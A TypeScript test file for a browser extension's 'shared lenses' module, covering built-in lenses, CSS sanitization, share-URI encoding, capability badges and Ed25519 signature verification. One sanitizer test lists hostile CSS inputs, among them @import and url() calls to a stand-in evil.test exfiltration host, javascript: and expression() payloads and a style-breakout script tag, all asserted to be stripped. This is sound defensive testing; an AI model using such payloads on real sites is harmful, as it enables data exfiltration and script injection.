// SPDX-License-Identifier: MIT
import test from 'node:test'
import assert from 'node:assert/strict'
import { generateKeyPairSync, sign } from 'node:crypto'
import {
  BUILT_IN_SHARED_LENSES,
  canonicalizeSharedLens,
  compileSharedLensesCss,
  decodeSharedLens,
  encodeSharedLens,
  inspectSharedLensCapabilities,
  sanitizeLensCss,
  verifySharedLensSignature,
  type SharedLens,
} from '../../src/shared/lenses.js'

test('BUILT_IN_SHARED_LENSES includes all 4 curated lenses with valid safe CSS and declarative badges', () => {
  const ids = BUILT_IN_SHARED_LENSES.map(l => l.id)
  assert.deepEqual(ids, ['trip-compare', 'senior-simplified', 'privacy-focus', 'no-dark-patterns'])

  const trip = BUILT_IN_SHARED_LENSES.find(l => l.id === 'trip-compare')
  assert.ok(trip?.badges && trip.badges.length >= 2)
  assert.ok(trip.badges.some(b => b.extract === 'price'))
  assert.ok(trip.badges.some(b => b.extract === 'rating'))

  const senior = BUILT_IN_SHARED_LENSES.find(l => l.id === 'senior-simplified')
  assert.ok(senior?.actionGuards && senior.actionGuards.length > 0)
  assert.ok(senior.actionGuards[0].selector.includes('delete'))

  const privacy = BUILT_IN_SHARED_LENSES.find(l => l.id === 'privacy-focus')
  assert.ok(privacy?.blurs?.some(s => s.includes('cc-')))

  for (const lens of BUILT_IN_SHARED_LENSES) {
    if (lens.css) assert.ok(sanitizeLensCss(lens.css).length > 0, `${lens.id} CSS should pass sanitization`)
  }
})

test('sanitizeLensCss fails closed on @import, javascript:, expression(), and external url()', () => {
  assert.equal(sanitizeLensCss('.price { color: green !important; }'), '.price { color: green !important; }')
  assert.equal(sanitizeLensCss('@import url("https://evil.test/x.css");'), '')
  assert.equal(sanitizeLensCss('@im/*trick*/port "evil.css";'), '')
  assert.equal(sanitizeLensCss('@\\69mport "evil.css";'), '')
  assert.equal(sanitizeLensCss('a { background: url(https://evil.test/exfil?k=1); }'), '')
  assert.equal(sanitizeLensCss('a { background: url(//evil.test/exfil); }'), '')
  assert.equal(sanitizeLensCss('a { background: url(javascript:alert(1)); }'), '')
  assert.equal(sanitizeLensCss('div { width: expression(alert(1)); }'), '')
  assert.equal(sanitizeLensCss('div { color: red; } </style><script>alert(1)</script>'), '')
  assert.equal(sanitizeLensCss('div { color: red; } /* unclosed comment'), '')
})

test('compileSharedLensesCss compiles only enabled lenses and protects content roots', () => {
  const lenses: SharedLens[] = BUILT_IN_SHARED_LENSES.map(l => ({
    ...l,
    enabled: l.id === 'privacy-focus' || l.id === 'no-dark-patterns',
  }))
  const css = compileSharedLensesCss(lenses)

  assert.ok(css.includes(':not(html):not(body):not(article):not(main):not([role="main"])'))
  assert.ok(css.includes('display: none !important;'))
  assert.ok(css.includes('filter: blur(10px) !important;'))
  assert.ok(!css.includes('rgba(254, 240, 138')) // trip-compare is disabled
})

test('encodeSharedLens and decodeSharedLens round-trip unicode payloads, badges, and reject malformed tokens', () => {
  const custom: SharedLens = {
    id: 'tokyo-deals',
    name: 'Tokyo Deals 🗼',
    description: 'Highlights ¥ prices and hides urgency modals',
    scope: 'travel',
    hosts: ['booking.com', 'rakuten.co.jp'],
    policy: 'readonly',
    css: '.price { font-weight: 700 !important; }',
    hides: ['.urgency-banner'],
    blurs: ['[data-sensitive]'],
    actionGuards: [{ id: 'g1', selector: 'button.pay', message: 'Confirm payment' }],
    badges: [{ id: 'b1', selector: '.price', extract: 'price', prefix: '¥', bg: '#fef08a', color: '#713f12' }],
    enabled: true,
    author: 'alice',
    signature: { alg: 'Ed25519', keyId: 'k1', value: 'sig-abc' },
  }

  const uri = encodeSharedLens(custom)
  assert.ok(uri.startsWith('vitamin-lens://v1/'))
  const decodedFromUri = decodeSharedLens(uri)
  assert.deepEqual(decodedFromUri, custom)

  const rawToken = uri.slice('vitamin-lens://v1/'.length)
  assert.deepEqual(decodeSharedLens(rawToken), custom)

  assert.equal(decodeSharedLens(''), null)
  assert.equal(decodeSharedLens('vitamin-lens://v1/!!!invalid!!!'), null)
  assert.equal(decodeSharedLens('e30'), null) // "{}" missing required fields
})

test('inspectSharedLensCapabilities returns human-readable trust badges and risk levels', () => {
  const trip = BUILT_IN_SHARED_LENSES.find(l => l.id === 'trip-compare')!
  const tripReport = inspectSharedLensCapabilities(trip)
  assert.equal(tripReport.policy, 'readonly')
  assert.equal(tripReport.signed, false)
  assert.deepEqual(
    tripReport.badges.map(b => b.label),
    ['CSS Styling', 'Data Badges'],
  )

  const fullAutonomous: SharedLens = {
    id: 'power-lens',
    name: 'Power Lens',
    description: 'Uses all capability planes',
    policy: 'autonomous',
    css: '.x { color: red; }',
    hides: ['.ad'],
    blurs: ['[data-sensitive]'],
    actionGuards: [{ id: 'g1', selector: '.buy', message: 'Check first' }],
    badges: [{ id: 'b1', selector: '.price', extract: 'price' }],
    enabled: true,
    signature: { alg: 'Ed25519', value: 'abc' },
  }
  const report = inspectSharedLensCapabilities(fullAutonomous)
  assert.equal(report.policy, 'autonomous')
  assert.equal(report.signed, true)
  assert.deepEqual(
    report.badges.map(b => b.label),
    ['CSS Styling', 'Hides Elements', 'Privacy Blur', 'Action Guard', 'Data Badges', 'Autonomous Mode'],
  )
  const autoBadge = report.badges.find(b => b.label === 'Autonomous Mode')
  assert.equal(autoBadge?.risk, 'high')
})

test('canonicalizeSharedLens produces deterministic sorted-key JSON excluding signature', () => {
  const lensA: SharedLens = {
    id: 'canon-test',
    name: 'Canon',
    description: 'Order A',
    policy: 'readonly',
    enabled: true,
    hides: ['.a', '.b'],
    badges: [{ id: 'b1', selector: '.price', extract: 'price' }],
    signature: { alg: 'Ed25519', value: 'ignored-1' },
  }
  const lensB: SharedLens = {
    enabled: true,
    policy: 'readonly',
    badges: [{ extract: 'price', selector: '.price', id: 'b1' }],
    hides: ['.a', '.b'],
    description: 'Order A',
    name: 'Canon',
    id: 'canon-test',
    signature: { alg: 'Ed25519', value: 'ignored-2' },
  }

  const canonA = canonicalizeSharedLens(lensA)
  const canonB = canonicalizeSharedLens(lensB)
  assert.equal(canonA, canonB)
  assert.ok(!canonA.includes('signature'))
  assert.equal(
    canonA,
    '{"badges":[{"extract":"price","id":"b1","selector":".price"}],"description":"Order A","enabled":true,"hides":[".a",".b"],"id":"canon-test","name":"Canon","policy":"readonly"}',
  )
})

test('verifySharedLensSignature performs real Web Crypto Ed25519 sign + verify round-trip and rejects tampering', async () => {
  const { publicKey, privateKey } = generateKeyPairSync('ed25519', {
    publicKeyEncoding: { type: 'spki', format: 'pem' },
    privateKeyEncoding: { type: 'pkcs8', format: 'pem' },
  })
  const otherPair = generateKeyPairSync('ed25519', {
    publicKeyEncoding: { type: 'spki', format: 'pem' },
    privateKeyEncoding: { type: 'pkcs8', format: 'pem' },
  })

  const unsigned: SharedLens = {
    id: 'signed-trip',
    name: 'Signed Trip Lens',
    description: 'Verified with Ed25519 Web Crypto',
    policy: 'readonly',
    css: '.price { font-weight: 700 !important; }',
    badges: [{ id: 'p1', selector: '.price', extract: 'price', prefix: '$' }],
    enabled: true,
    author: 'alice',
  }

  const canonical = canonicalizeSharedLens(unsigned)
  const sigValue = sign(null, Buffer.from(canonical, 'utf8'), privateKey).toString('base64url')
  const signedLens: SharedLens = {
    ...unsigned,
    signature: { alg: 'Ed25519', keyId: 'alice-ed25519', value: sigValue },
  }

  // Valid signature verifies cleanly (even after share URI round-trip).
  const okResult = await verifySharedLensSignature(signedLens, publicKey)
  assert.deepEqual(okResult, { ok: true, verified: true })

  const roundTripped = decodeSharedLens(encodeSharedLens(signedLens))
  assert.ok(roundTripped)
  const rtResult = await verifySharedLensSignature(roundTripped, publicKey)
  assert.deepEqual(rtResult, { ok: true, verified: true })

  // Tampering with payload fails verification.
  const tampered: SharedLens = { ...signedLens, css: '.price { color: red !important; }' }
  const tamperedResult = await verifySharedLensSignature(tampered, publicKey)
  assert.equal(tamperedResult.ok, false)
  assert.equal(tamperedResult.verified, false)
  assert.equal(tamperedResult.reason, 'invalid_signature')

  // Wrong public key fails verification.
  const wrongKeyResult = await verifySharedLensSignature(signedLens, otherPair.publicKey)
  assert.equal(wrongKeyResult.ok, false)
  assert.equal(wrongKeyResult.verified, false)
  assert.equal(wrongKeyResult.reason, 'invalid_signature')

  // Edge cases: missing signature, unsupported algorithm, invalid PEM.
  const missingResult = await verifySharedLensSignature(unsigned, publicKey)
  assert.equal(missingResult.verified, false)
  assert.equal(missingResult.reason, 'missing_signature')

  const badAlgResult = await verifySharedLensSignature(
    { ...unsigned, signature: { alg: 'RS256', value: sigValue } },
    publicKey,
  )
  assert.equal(badAlgResult.verified, false)
  assert.equal(badAlgResult.reason, 'unsupported_algorithm')

  const badPemResult = await verifySharedLensSignature(signedLens, 'not-a-pem')
  assert.equal(badPemResult.verified, false)
  assert.equal(badPemResult.reason, 'invalid_public_key')
})
